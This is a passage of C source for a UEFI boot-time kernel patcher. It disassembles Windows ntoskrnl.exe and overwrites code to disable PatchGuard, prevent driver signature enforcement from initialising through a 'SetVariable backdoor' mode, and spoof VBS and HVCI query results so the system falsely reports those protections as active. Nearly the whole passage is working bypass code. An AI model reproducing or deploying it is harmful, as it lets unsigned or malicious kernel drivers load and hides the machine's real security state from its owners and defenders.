		KiMcaDeferredRecoveryServiceCallers[1] = FindFunctionStart(ImageBase, NtHeaders, KiMcaDeferredRecoveryServiceCallers[1]);
		if (KiMcaDeferredRecoveryServiceCallers[0] == NULL || KiMcaDeferredRecoveryServiceCallers[1] == NULL)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find KiMcaDeferredRecoveryService callers.\r\n");
			return EFI_NOT_FOUND;
		}
	}

	// We need KiSwInterruptDispatch to call ExAllocatePool2 for our preferred method to work, because we rely on it to
	// return null for zero pool tags. Windows 10 20H1 does export ExAllocatePool2, but without using it where we need it.
	CONST BOOLEAN FindGlobalPgContext = BuildNumber >= 20348 && GetProcedureAddress((UINTN)ImageBase, NtHeaders, "ExAllocatePool2") != NULL;

	// Search for KiSwInterrupt[Dispatch] and optionally its global PatchGuard context (named g_PgContext here). Both of these only exist on Windows >= 10
	UINT8* KiSwInterruptPatternAddress = NULL, *gPgContext = NULL;
	if (BuildNumber >= 10240)
	{
		StartRva = TextSection->VirtualAddress;
		SizeOfRawData = TextSection->SizeOfRawData;
		StartVa = (UINT8*)ImageBase + StartRva;

		PRINT_KERNEL_PATCH_MSG(L"== Searching for nt!KiSwInterrupt pattern in .text ==\r\n");
		UINT8* KiSwInterruptDispatchAddress = NULL;
		CONST EFI_STATUS FindKiSwInterruptStatus = FindPattern(SigKiSwInterrupt,
																0xCC,
																sizeof(SigKiSwInterrupt),
																StartVa,
																SizeOfRawData,
																(VOID**)&KiSwInterruptPatternAddress);
		if (EFI_ERROR(FindKiSwInterruptStatus))
		{
			// This is not a fatal error as the system can still boot without patching g_PgContext or KiSwInterrupt.
			// However note that in this case, any attempt to issue int 20h from kernel mode later will result in a bugcheck.
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find KiSwInterrupt. Skipping patch.\r\n");
		}
		else
		{
			ASSERT(SigKiSwInterrupt[SigKiSwInterruptCallOffset] == 0xE8 && SigKiSwInterrupt[SigKiSwInterruptCliOffset] == 0xFA);
			CONST INT32 Relative = *(INT32*)(KiSwInterruptPatternAddress + SigKiSwInterruptCallOffset + 1);
			KiSwInterruptDispatchAddress = KiSwInterruptPatternAddress + SigKiSwInterruptCliOffset + Relative;
			
			PRINT_KERNEL_PATCH_MSG(L"    Found KiSwInterrupt pattern at 0x%llX.\r\n", (UINTN)KiSwInterruptPatternAddress);
		}

		if (KiSwInterruptDispatchAddress != NULL && FindGlobalPgContext)
		{
			// Start decode loop
			Context.Length = 128;
			Context.Offset = 0;
			while ((Context.InstructionAddress = (ZyanU64)(KiSwInterruptDispatchAddress + Context.Offset),
					Status = ZydisDecoderDecodeFull(&Context.Decoder,
													(VOID*)Context.InstructionAddress,
													Context.Length - Context.Offset,
													&Context.Instruction,
													Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
			{
				if (!ZYAN_SUCCESS(Status))
				{
					Context.Offset++;
					continue;
				}

				// Check if this is 'mov REG, ds:g_PgContext'
				if (Context.Instruction.operand_count == 2 &&
					Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV &&
					(Context.Instruction.attributes & ZYDIS_ATTRIB_ACCEPTS_SEGMENT) != 0 &&
					Context.Operands[0].type == ZYDIS_OPERAND_TYPE_REGISTER &&
					Context.Operands[1].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[1].mem.base == ZYDIS_REGISTER_RIP &&
					(Context.Operands[1].mem.segment == ZYDIS_REGISTER_CS || Context.Operands[1].mem.segment == ZYDIS_REGISTER_DS))
				{
					if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[1], Context.InstructionAddress, (ZyanU64*)&gPgContext)) &&
						FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
					{
						PRINT_KERNEL_PATCH_MSG(L"    Found g_PgContext at 0x%llX.\r\n", (UINTN)gPgContext);
						break;
					}
				}

				Context.Offset += Context.Instruction.length;
			}
		}
	}

	// We have all the addresses we need; now do the actual patching.
	CONST UINT8 Yes[] = { 0xB0, 0x01, 0xC3 }; // mov al, 1; ret
	CONST UINT8 No[] = { 0x33, 0xC0, 0xC3 };  // xor eax, eax; ret
	CopyWpMem(KeInitAmd64SpecificState, No, sizeof(No));
	CopyWpMem(CcInitializeBcbProfiler, Yes, sizeof(Yes));
	if (ExpLicenseWatchInitWorker != NULL)
		CopyWpMem(ExpLicenseWatchInitWorker, No, sizeof(No));
	if (KiVerifyScopesExecute != NULL)
		CopyWpMem(KiVerifyScopesExecute, No, sizeof(No));
	if (KiMcaDeferredRecoveryServiceCallers[0] != NULL && KiMcaDeferredRecoveryServiceCallers[1] != NULL)
	{
		CopyWpMem(KiMcaDeferredRecoveryServiceCallers[0], No, sizeof(No));
		CopyWpMem(KiMcaDeferredRecoveryServiceCallers[1], No, sizeof(No));
	}
	if (gPgContext != NULL)
	{
		CONST UINT64 NewPgContextAddress = (UINT64)ImageBase + InitSection->VirtualAddress; // Address in discardable section
		CopyWpMem(gPgContext, &NewPgContextAddress, sizeof(NewPgContextAddress));
	}
	else if (KiSwInterruptPatternAddress != NULL)
	{
		SetWpMem(KiSwInterruptPatternAddress, sizeof(SigKiSwInterrupt), 0x90); // 11 x nop
	}

	// Print info
	PRINT_KERNEL_PATCH_MSG(L"\r\n    Patched KeInitAmd64SpecificState [RVA: 0x%X].\r\n",
		(UINT32)(KeInitAmd64SpecificState - ImageBase));
	PRINT_KERNEL_PATCH_MSG(L"    Patched %ls [RVA: 0x%X].\r\n",
		FuncName, (UINT32)(CcInitializeBcbProfiler - ImageBase));
	if (ExpLicenseWatchInitWorker != NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Patched ExpLicenseWatchInitWorker [RVA: 0x%X].\r\n",
			(UINT32)(ExpLicenseWatchInitWorker - ImageBase));
	}
	if (KiVerifyScopesExecute != NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Patched KiVerifyScopesExecute [RVA: 0x%X].\r\n",
			(UINT32)(KiVerifyScopesExecute - ImageBase));
	}
	if (KiMcaDeferredRecoveryServiceCallers[0] != NULL && KiMcaDeferredRecoveryServiceCallers[1] != NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Patched KiMcaDeferredRecoveryService [RVAs: 0x%X, 0x%X].\r\n",
			(UINT32)(KiMcaDeferredRecoveryServiceCallers[0] - ImageBase),
			(UINT32)(KiMcaDeferredRecoveryServiceCallers[1] - ImageBase));
	}
	if (gPgContext != NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Patched g_PgContext [RVA: 0x%X].\r\n",
			(UINT32)(gPgContext - ImageBase));
	}
	else if (KiSwInterruptPatternAddress != NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Patched KiSwInterrupt [RVA: 0x%X].\r\n",
			(UINT32)(KiSwInterruptPatternAddress - ImageBase));
	}

	return EFI_SUCCESS;
}

//
// Disables DSE for the duration of the boot by preventing it from initializing.
// This function is only called if DseBypassMethod is DSE_DISABLE_AT_BOOT, or if the Windows version is Vista or 7
// and DseBypassMethod is DSE_DISABLE_SETVARIABLE_HOOK. In the latter case, only one byte is patched to make
// the SetVariable backdoor safe to use more than once. DSE will still be fully initialized in this case.
// All code accessed here is located in the PAGE section.
//
STATIC
EFI_STATUS
EFIAPI
DisableDSE(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	IN EFIMIRAGE_DSE_BYPASS_TYPE BypassType,
	IN UINT16 BuildNumber
	)
{
	if (BypassType == DSE_DISABLE_NONE)
		return EFI_INVALID_PARAMETER;

	CONST UINT32 PageSizeOfRawData = PageSection->SizeOfRawData;
	CONST UINT8* PageStartVa = ImageBase + PageSection->VirtualAddress;

	// Find the ntoskrnl.exe IAT address for CI.dll!CiInitialize
	VOID* CiInitialize;
	CONST EFI_STATUS IatStatus = FindIATAddressForImport(ImageBase,
														NtHeaders,
														"CI.dll",
														"CiInitialize",
														&CiInitialize);
	if (EFI_ERROR(IatStatus))
	{
		PRINT_KERNEL_PATCH_MSG(L"Failed to find IAT address of CI.dll!CiInitialize.\r\n");
		return IatStatus;
	}

	PRINT_KERNEL_PATCH_MSG(L"\r\n== Disassembling PAGE to find nt!SepInitializeCodeIntegrity 'mov ecx, xxx' ==\r\n");

	// Initialize Zydis
	ZYDIS_CONTEXT Context;
	ZyanStatus Status = ZydisInit(NtHeaders, &Context);
	if (!ZYAN_SUCCESS(Status))
	{
		PRINT_KERNEL_PATCH_MSG(L"Failed to initialize disassembler engine.\r\n");
		return EFI_LOAD_ERROR;
	}

	UINT8* SepInitializeCodeIntegrityMovEcxAddress = NULL;

	if (BuildNumber < 9200)
	{
		// On Windows Vista/7 we have an enormously annoying import thunk in .text to find. All it does is 'jmp __imp_CiInitialize'.
		// SepInitializeCodeIntegrity will then call this thunk. What a waste
		CONST PEFI_IMAGE_SECTION_HEADER TextSection = IMAGE_FIRST_SECTION(NtHeaders);
		VOID* JmpCiInitializeAddress = NULL;
		Context.Length = TextSection->SizeOfRawData;
		Context.Offset = 0;

		// Start decode loop
		while ((Context.InstructionAddress = (ZyanU64)(ImageBase + TextSection->VirtualAddress + Context.Offset),
				Status = ZydisDecoderDecodeFull(&Context.Decoder,
												(VOID*)Context.InstructionAddress,
												Context.Length - Context.Offset,
												&Context.Instruction,
												Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
		{
			if (!ZYAN_SUCCESS(Status))
			{
				Context.Offset++;
				continue;
			}

			if ((Context.Instruction.operand_count == 2 &&
				Context.Operands[0].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[0].mem.base == ZYDIS_REGISTER_RIP) &&
				Context.Instruction.mnemonic == ZYDIS_MNEMONIC_JMP)
			{
				// Check if this is 'jmp qword ptr ds:[CiInitialize IAT RVA]'
				ZyanU64 OperandAddress = 0;
				if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &OperandAddress)) &&
					OperandAddress == (UINTN)CiInitialize)
				{
					JmpCiInitializeAddress = (VOID*)Context.InstructionAddress;
					break;
				}
			}

			Context.Offset += Context.Instruction.length;
		}

		if (JmpCiInitializeAddress == NULL)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find 'jmp __imp_CiInitialize' import thunk.\r\n");
			return EFI_NOT_FOUND;
		}

		// Make this the new 'IAT address' to simplify checks below
		CiInitialize = JmpCiInitializeAddress;
	}

	UINT8* LastMovIntoEcx = NULL; // Keep track of 'mov ecx, xxx' - the last one before call/jmp cs:__imp_CiInitialize is the one we want to patch
	Context.Length = PageSizeOfRawData;
	Context.Offset = 0;

	// Start decode loop
	while ((Context.InstructionAddress = (ZyanU64)(PageStartVa + Context.Offset),
			Status = ZydisDecoderDecodeFull(&Context.Decoder,
											(VOID*)Context.InstructionAddress,
											Context.Length - Context.Offset,
											&Context.Instruction,
											Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
	{
		if (!ZYAN_SUCCESS(Status))
		{
			Context.Offset++;
			continue;
		}

		// Check if this is a 2-byte (size of our patch) 'mov ecx, <anything>' and store the instruction address if so
		if (Context.Instruction.operand_count == 2 && Context.Instruction.length == 2 && Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV &&
			Context.Operands[0].type == ZYDIS_OPERAND_TYPE_REGISTER && Context.Operands[0].reg.value == ZYDIS_REGISTER_ECX &&
			FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
		{
			LastMovIntoEcx = (UINT8*)Context.InstructionAddress;
		}
		else if ((BuildNumber >= 9200 &&
				((Context.Instruction.operand_count == 2 || Context.Instruction.operand_count == 4) &&
				(Context.Operands[0].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[0].mem.base == ZYDIS_REGISTER_RIP) &&
				((Context.Instruction.mnemonic == ZYDIS_MNEMONIC_JMP && Context.Instruction.operand_count == 2) ||
				(Context.Instruction.mnemonic == ZYDIS_MNEMONIC_CALL && Context.Instruction.operand_count == 4))))
			||
			(BuildNumber < 9200 &&
				(Context.Instruction.operand_count == 4 &&
				Context.Operands[0].type == ZYDIS_OPERAND_TYPE_IMMEDIATE && Context.Operands[0].imm.is_relative == ZYAN_TRUE &&
				Context.Instruction.mnemonic == ZYDIS_MNEMONIC_CALL)))
		{
			// Check if this is
			// 'call IMM:CiInitialize thunk'				// E8 ?? ?? ?? ??			// Windows Vista/7
			// or
			// 'jmp qword ptr ds:[CiInitialize IAT RVA]'	// 48 FF 25 ?? ?? ?? ??		// Windows 8 through 10.0.15063.0
			// or
			// 'call qword ptr ds:[CiInitialize IAT RVA]'	// FF 15 ?? ?? ?? ??		// Windows 10.0.16299.0+
			ZyanU64 OperandAddress = 0;
			if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &OperandAddress)) &&
				OperandAddress == (UINTN)CiInitialize && LastMovIntoEcx != NULL &&
				FindFunctionStart(ImageBase, NtHeaders, LastMovIntoEcx) ==
					FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress))
			{
				SepInitializeCodeIntegrityMovEcxAddress = LastMovIntoEcx;
				PRINT_KERNEL_PATCH_MSG(L"    Found 'mov ecx, xxx' in SepInitializeCodeIntegrity [RVA: 0x%X].\r\n",
					(UINT32)(SepInitializeCodeIntegrityMovEcxAddress - ImageBase));
				break;
			}
		}

		Context.Offset += Context.Instruction.length;
	}

	if (SepInitializeCodeIntegrityMovEcxAddress == NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Failed to find SepInitializeCodeIntegrity 'mov ecx, xxx' pattern.\r\n");
		return EFI_NOT_FOUND;
	}

	ZyanU64 gCiEnabled = 0;
	if (BuildNumber < 9200)
	{
		// On Windows Vista/7, find g_CiEnabled now because it's a few bytes away and we'll it need later
		Context.Length = 32;
		Context.Offset = 0;

		while ((Context.InstructionAddress = (ZyanU64)(SepInitializeCodeIntegrityMovEcxAddress + Context.Offset),
				Status = ZydisDecoderDecodeFull(&Context.Decoder,
												(VOID*)Context.InstructionAddress,
												Context.Length - Context.Offset,
												&Context.Instruction,
												Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
		{
			if (!ZYAN_SUCCESS(Status))
			{
				Context.Offset++;
				continue;
			}

			// Check if this is 'mov g_CiEnabled, REG8'
			if (Context.Instruction.operand_count == 2 &&
				Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV &&
				Context.Operands[0].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[0].mem.base == ZYDIS_REGISTER_RIP &&
				Context.Operands[1].type == ZYDIS_OPERAND_TYPE_REGISTER)
			{
				if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &gCiEnabled)) &&
					FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
				{
					PRINT_KERNEL_PATCH_MSG(L"    Found g_CiEnabled at 0x%llX.\r\n", gCiEnabled);
					break;
				}
			}

			Context.Offset += Context.Instruction.length;
		}

		if (gCiEnabled == 0)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find g_CiEnabled.\r\n");
			return EFI_NOT_FOUND;
		}
	}

	PRINT_KERNEL_PATCH_MSG(L"== Disassembling PAGE to find nt!SeValidateImageData '%S' ==\r\n",
		(BuildNumber >= 9200 ? L"mov eax, 0xC0000428" : L"cmp g_CiEnabled, al"));
	UINT8 *SeValidateImageDataMovEaxAddress = NULL, *SeValidateImageDataJzAddress = NULL;

	// Start decode loop
	Context.Length = PageSizeOfRawData;
	Context.Offset = 0;
	while ((Context.InstructionAddress = (ZyanU64)(PageStartVa + Context.Offset),
			Status = ZydisDecoderDecodeFull(&Context.Decoder,
											(VOID*)Context.InstructionAddress,
											Context.Length - Context.Offset,
											&Context.Instruction,
											Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
	{
		if (!ZYAN_SUCCESS(Status))
		{
			Context.Offset++;
			continue;
		}

		// On Windows >= 8, check if this is 'mov eax, 0xC0000428' (STATUS_INVALID_IMAGE_HASH) in SeValidateImageData
		if ((BuildNumber >= 9200 &&
			(Context.Instruction.operand_count == 2 && Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV) &&
			(Context.Operands[0].type == ZYDIS_OPERAND_TYPE_REGISTER && Context.Operands[0].reg.value == ZYDIS_REGISTER_EAX) &&
			Context.Operands[1].type == ZYDIS_OPERAND_TYPE_IMMEDIATE && (Context.Operands[1].imm.value.s & 0xFFFFFFFFLL) == 0xc0000428LL) &&
			FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
		{
			// Exclude false positives: next instruction must be jmp rel32 (Win 8), jmp rel8 (Win 8.1/10) or ret
			CONST UINT8* Address = (UINT8*)Context.InstructionAddress;
			CONST UINT8 JmpOpcode = BuildNumber >= 9600 ? 0xEB : 0xE9;
			if (Context.Instruction.length == 5 && Address[0] == 0xB8 &&
				Context.Offset + Context.Instruction.length < Context.Length &&
				(Address[5] == JmpOpcode || Address[5] == 0xC3))
			{
				SeValidateImageDataMovEaxAddress = (UINT8*)Address;
				PRINT_KERNEL_PATCH_MSG(L"    Found 'mov eax, 0xC0000428' in SeValidateImageData [RVA: 0x%X].\r\n",
					(UINT32)(SeValidateImageDataMovEaxAddress - ImageBase));
				break;
			}
		}
		// On Windows Vista/7, check if this is 'cmp g_CiEnabled, al' in SeValidateImageData
		else if (BuildNumber < 9200 &&
			(Context.Instruction.operand_count == 3 && Context.Instruction.mnemonic == ZYDIS_MNEMONIC_CMP) &&
			(Context.Operands[0].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[0].mem.base == ZYDIS_REGISTER_RIP) &&
			(Context.Operands[1].type == ZYDIS_OPERAND_TYPE_REGISTER && Context.Operands[1].reg.value == ZYDIS_REGISTER_AL))
		{
			ZyanU64 OperandAddress = 0;
			if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &OperandAddress)) &&
				OperandAddress == gCiEnabled &&
				FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
			{
				// Verify the next instruction is jz, and store its address instead of the cmp, as we will be patching the jz
				CONST UINT8* Address = (UINT8*)Context.InstructionAddress;
				if (Context.Offset + Context.Instruction.length < Context.Length &&
					Address[Context.Instruction.length] == 0x74)
				{
					SeValidateImageDataJzAddress = (UINT8*)(Address + Context.Instruction.length);
					PRINT_KERNEL_PATCH_MSG(L"    Found 'cmp g_CiEnabled, al' in SeValidateImageData [RVA: 0x%X].\r\n",
						(UINT32)(Address - ImageBase));
					break;
				}
			}
		}

		Context.Offset += Context.Instruction.length;
	}

	if (SeValidateImageDataMovEaxAddress == NULL && SeValidateImageDataJzAddress == NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Failed to find SeValidateImageData '%S' pattern.\r\n",
			(BuildNumber >= 9200 ? L"mov eax, 0xC0000428" : L"cmp g_CiEnabled, al"));
		return EFI_NOT_FOUND;
	}

	// We have all the addresses we need; now do the actual patching.
	// SepInitializeCodeIntegrity is only patched when using the 'nuke option' DSE_DISABLE_AT_BOOT.
	if (BypassType == DSE_DISABLE_AT_BOOT)
	{
		CONST UINT16 ZeroEcx = 0xC931;
		CopyWpMem(SepInitializeCodeIntegrityMovEcxAddress, &ZeroEcx, sizeof(ZeroEcx));					// xor ecx, ecx
	}

	// SeValidateImageData *must* be patched on Windows Vista and 7 regardless of the DSE bypass method.
	// On Windows >= 8, again require DSE_DISABLE_AT_BOOT to do anything as it is otherwise harmless.
	if (BuildNumber < 9200 && BypassType != DSE_DISABLE_NONE)
		SetWpMem(SeValidateImageDataJzAddress, sizeof(UINT8), 0xEB);									// jmp
	else if (BypassType == DSE_DISABLE_AT_BOOT)
	{
		CONST UINT32 Zero = 0;
		CopyWpMem(SeValidateImageDataMovEaxAddress + 1 /*skip existing mov*/, &Zero, sizeof(Zero));		// mov eax, 0
	}

	return EFI_SUCCESS;
}

STATIC
EFI_STATUS
EFIAPI
FindSeCodeIntegrityQueryInformationPatch(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	OUT UINT8** Found
	)
{
	CONST UINT8* PageStart = ImageBase + PageSection->VirtualAddress;
	VOID* Match = NULL;
	CONST EFI_STATUS Status = FindUniquePattern(SigSeCodeIntegrityQueryInformation, 0xCC,
		sizeof(SigSeCodeIntegrityQueryInformation), PageStart, PageSection->SizeOfRawData,
		&Match);
	if (EFI_ERROR(Status))
		return Status;

	UINT8* CONST Site = (UINT8*)Match;
	CONST UINTN Offset = (UINTN)(Site - PageStart);
	if (sizeof(SeCodeIntegrityQueryInformationPatchTemplate) > PageSection->SizeOfRawData - Offset ||
		FindFunctionStart(ImageBase, NtHeaders, Site) != Site ||
		FindFunctionStart(ImageBase, NtHeaders,
			Site + sizeof(SeCodeIntegrityQueryInformationPatchTemplate) - 1) != Site)
		return EFI_UNSUPPORTED;
	*Found = Site;
	return EFI_SUCCESS;
}

STATIC
VOID
EFIAPI
ApplySeCodeIntegrityQueryInformationPatch(
	IN CONST UINT8* ImageBase,
	IN UINT8* Found,
	IN UINT32 Options
	)
{
	UINT8 Patch[sizeof(SeCodeIntegrityQueryInformationPatchTemplate)];
	CopyMem(Patch, SeCodeIntegrityQueryInformationPatchTemplate, sizeof(Patch));
	CopyMem(Patch + SECI_OPTIONS_IMMEDIATE_OFFSET, &Options, sizeof(Options));
	CopyWpMem(Found, Patch, sizeof(Patch));
	PRINT_KERNEL_PATCH_MSG(L"    Patched SeCodeIntegrityQueryInformation [RVA: 0x%X].\r\n",
		(UINT32)(Found - ImageBase));
}

typedef struct _VBS_QUERY_PATCH_SITES
{
	UINT8* Case;
	UINT8* Success;
	UINT8* Tail;
	UINT8* Hypervisor;
	UINT8* CodeIntegrity;
} VBS_QUERY_PATCH_SITES;

STATIC
BOOLEAN
EFIAPI
PatchRangesOverlap(
	IN UINTN First,
	IN UINTN FirstSize,
	IN UINTN Second,
	IN UINTN SecondSize
	)
{
	return First < Second + SecondSize && Second < First + FirstSize;
}

// The 0x5B query delegates to a separate PAGE helper; its short byte signature alone
// cannot establish that the helper belongs to ExpQuerySystemInformation.
STATIC
BOOLEAN
EFIAPI
HasDirectCallFromQuery(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	IN CONST UINT8* QueryFunction,
	IN CONST UINT8* Callee
	)
{
	CONST UINT8* PageStart = ImageBase + PageSection->VirtualAddress;
	for (UINTN Offset = (UINTN)(QueryFunction - PageStart);
		Offset + 5 <= PageSection->SizeOfRawData; ++Offset)
	{
		CONST UINT8* Address = PageStart + Offset;
		if (*Address != 0xE8)
			continue;
		INT32 Relative;
		CopyMem(&Relative, Address + 1, sizeof(Relative));
		CONST INT64 TargetRva = (INT64)(Address - ImageBase) + 5 + Relative;
		if (TargetRva == (INT64)(Callee - ImageBase) &&
			FindFunctionStart(ImageBase, NtHeaders, Address) == QueryFunction)
			return TRUE;
	}
	return FALSE;
}

STATIC
EFI_STATUS
EFIAPI
ValidateVbsQueryPatchSites(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	IN CONST VBS_QUERY_PATCH_SITES* Sites
	)
{
	CONST UINT8* PageStart = ImageBase + PageSection->VirtualAddress;
	CONST UINT8* PageEnd = PageStart + PageSection->SizeOfRawData;
	UINT8* QueryFunction = FindFunctionStart(ImageBase, NtHeaders, Sites->Case);
	UINT8* HypervisorFunction = FindFunctionStart(ImageBase, NtHeaders, Sites->Hypervisor);
	if (QueryFunction == NULL || QueryFunction < PageStart || QueryFunction >= PageEnd ||
		HypervisorFunction == NULL || HypervisorFunction < PageStart ||
		HypervisorFunction >= PageEnd || HypervisorFunction == QueryFunction ||
		Sites->CodeIntegrity == QueryFunction || Sites->CodeIntegrity == HypervisorFunction ||
		FindFunctionStart(ImageBase, NtHeaders, Sites->Success) != QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders,
			Sites->Success + sizeof(IsolatedUserModeStub) - 1) != QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders, Sites->Tail) != QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders,
			Sites->Hypervisor + sizeof(HypervisorInformationVbsBytePatch) - 1) != HypervisorFunction ||
		!HasDirectCallFromQuery(ImageBase, NtHeaders, PageSection,
			QueryFunction, HypervisorFunction))
		return EFI_UNSUPPORTED;

	CONST UINTN Ium = (UINTN)(Sites->Success - PageStart);
	CONST UINTN Hv = (UINTN)(Sites->Hypervisor - PageStart);
	CONST UINTN Ci = (UINTN)(Sites->CodeIntegrity - PageStart);
	if (PatchRangesOverlap(Ium, sizeof(IsolatedUserModeStub), Hv,
			sizeof(HypervisorInformationVbsBytePatch)) ||
		PatchRangesOverlap(Ium, sizeof(IsolatedUserModeStub), Ci,
			sizeof(SeCodeIntegrityQueryInformationPatchTemplate)) ||
		PatchRangesOverlap(Hv, sizeof(HypervisorInformationVbsBytePatch), Ci,
			sizeof(SeCodeIntegrityQueryInformationPatchTemplate)))
		return EFI_UNSUPPORTED;
	return EFI_SUCCESS;
}

STATIC
EFI_STATUS
EFIAPI
FakeVbsQuerySet(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	IN UINT8 Mode
	)
{
	VBS_QUERY_PATCH_SITES Sites = { 0 };
	EFI_STATUS Status = FindIsolatedUserModeInformationPatch(ImageBase, PageSection,
		&Sites.Case, &Sites.Success, &Sites.Tail);
	if (!EFI_ERROR(Status))
		Status = FindHypervisorInformationPatch(ImageBase, PageSection, &Sites.Hypervisor);
	if (!EFI_ERROR(Status))
		Status = FindSeCodeIntegrityQueryInformationPatch(ImageBase, NtHeaders,
			PageSection, &Sites.CodeIntegrity);
	if (!EFI_ERROR(Status))
		Status = ValidateVbsQueryPatchSites(ImageBase, NtHeaders, PageSection, &Sites);
	if (EFI_ERROR(Status))
		return Status;

	ApplyIsolatedUserModeInformationPatch(ImageBase, Sites.Success, Sites.Tail, Mode);
	ApplyHypervisorInformationPatch(ImageBase, Sites.Hypervisor);
	CONST UINT32 Options = SECI_OPTIONS_BASE |
		(Mode == 2 ? SECI_OPTIONS_HVCI_AUDIT : SECI_OPTIONS_HVCI_STRICT);
	ApplySeCodeIntegrityQueryInformationPatch(ImageBase, Sites.CodeIntegrity, Options);
	gVbsQueryPatched = TRUE;
	return EFI_SUCCESS;
}

//
// Patches ntoskrnl.exe
//
EFI_STATUS
EFIAPI
PatchNtoskrnl(
	IN CONST VOID* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders
	)
{
	gVbsQueryPatched = FALSE;
	if (ImageBase == NULL || NtHeaders == NULL)
		return EFI_LOAD_ERROR;

	PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] ntoskrnl.exe at 0x%llX, size 0x%llX\r\n", (UINTN)ImageBase, (UINTN)NtHeaders->OptionalHeader.SizeOfImage);

	// Print file and version info
	UINT16 MajorVersion = 0, MinorVersion = 0, BuildNumber = 0, Revision = 0;
	UINT32 FileFlags = 0;
	EFI_STATUS Status = GetPeFileVersionInfo(ImageBase, HEADER_FIELD(NtHeaders, SizeOfImage), &MajorVersion, &MinorVersion, &BuildNumber, &Revision, &FileFlags);
	if (EFI_ERROR(Status))
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Cannot determine ntoskrnl.exe version (%r).\r\n", Status);
		return Status;
	}
	PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Patching ntoskrnl.exe v%u.%u.%u.%u...\r\n", MajorVersion, MinorVersion, BuildNumber, Revision);
	gKernelPatchInfo.KernelBuildNumber = BuildNumber;
	if (BuildNumber < 6001)
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] ntoskrnl.exe requires Windows Vista SP1 or newer.\r\n");
		return EFI_UNSUPPORTED;
	}
	if ((FileFlags & VS_FF_DEBUG) != 0)
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Checked kernels are not supported.\r\n");
		return EFI_UNSUPPORTED;
	}

	// Find the INIT and PAGE sections
	PEFI_IMAGE_SECTION_HEADER InitSection = NULL, TextSection = NULL, PageSection = NULL;
	PEFI_IMAGE_SECTION_HEADER Section = IMAGE_FIRST_SECTION(NtHeaders);
	for (UINT16 i = 0; i < NtHeaders->FileHeader.NumberOfSections; ++i)
	{
		CHAR8 SectionName[EFI_IMAGE_SIZEOF_SHORT_NAME + 1];
		CopyMem(SectionName, Section->Name, EFI_IMAGE_SIZEOF_SHORT_NAME);
		SectionName[EFI_IMAGE_SIZEOF_SHORT_NAME] = '\0';

		if (AsciiStrCmp(SectionName, "INIT") == 0)
			InitSection = Section;
		else if (AsciiStrCmp(SectionName, ".text") == 0)
			TextSection = Section;
		else if (AsciiStrCmp(SectionName, "PAGE") == 0)
			PageSection = Section;

		Section++;
	}

	if (InitSection == NULL || TextSection == NULL || PageSection == NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] ntoskrnl.exe is missing INIT, .text or PAGE.\r\n");
		return EFI_NOT_FOUND;
	}

